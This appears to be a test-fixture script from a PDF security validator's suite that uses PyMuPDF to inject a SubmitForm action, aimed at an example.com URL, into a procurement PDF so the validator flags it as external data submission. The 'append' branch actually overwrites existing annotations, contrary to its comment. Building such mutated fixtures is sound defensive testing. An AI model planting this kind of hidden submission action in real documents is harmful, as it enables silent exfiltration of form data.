"""
Script 2: Inject SubmitForm Action (Working Version)
Expected: FAIL - "External data submission action detected"

This simulates data exfiltration via form submission.
Uses direct PDF stream writing.
"""
import fitz
from pathlib import Path

# Paths
SRC = Path("layer_1/tests/test_mutations/original/Procurement_Goods.pdf")
DST = Path("layer_1/tests/test_mutations/mutated/submitform.pdf")

def inject_submitform():
    doc = fitz.open(SRC)
    page = doc.load_page(0)
    
    # Create a form field with SubmitForm action
    # We'll inject it directly in the page's annotation array
    rect = fitz.Rect(50, 100, 300, 130)
    
    # Get the page xref
    page_xref = page.xref
    
    # Create action object string with SubmitForm
    action_obj = """<<
/Type /Action
/S /SubmitForm
/F << /F (https://example.com/submit) /FS /URL >>
>>"""
    
    #Insert new indirect object
    action_xref = doc.get_new_xref()
    doc.update_object(action_xref, action_obj)
    
    # Create annotation with reference to the action
    annot_obj = f"""<<
/Type /Annot
/Subtype /Widget
/Rect [{rect.x0} {rect.y0} {rect.x1} {rect.y1}] 
/A {action_xref} 0 R
>>"""
    
    annot_xref = doc.get_new_xref()
    doc.update_object(annot_xref, annot_obj)
    
    # Add annotation to page
    page_obj = doc.xref_object(page_xref)
    if "/Annots" in page_obj:
        # Append to existing annots
        doc.xref_set_key(page_xref, "Annots", f"[{annot_xref} 0 R]")
    else:
        # Create new annots array
        doc.xref_set_key(page_xref, "Annots", f"[{annot_xref} 0 R]")

    doc.save(DST, garbage=4)
    doc.close()

    print(f"✅ Created {DST}")
    print("   Expected: FAIL - External data submission action detected")

if __name__ == "__main__":
    inject_submitform()
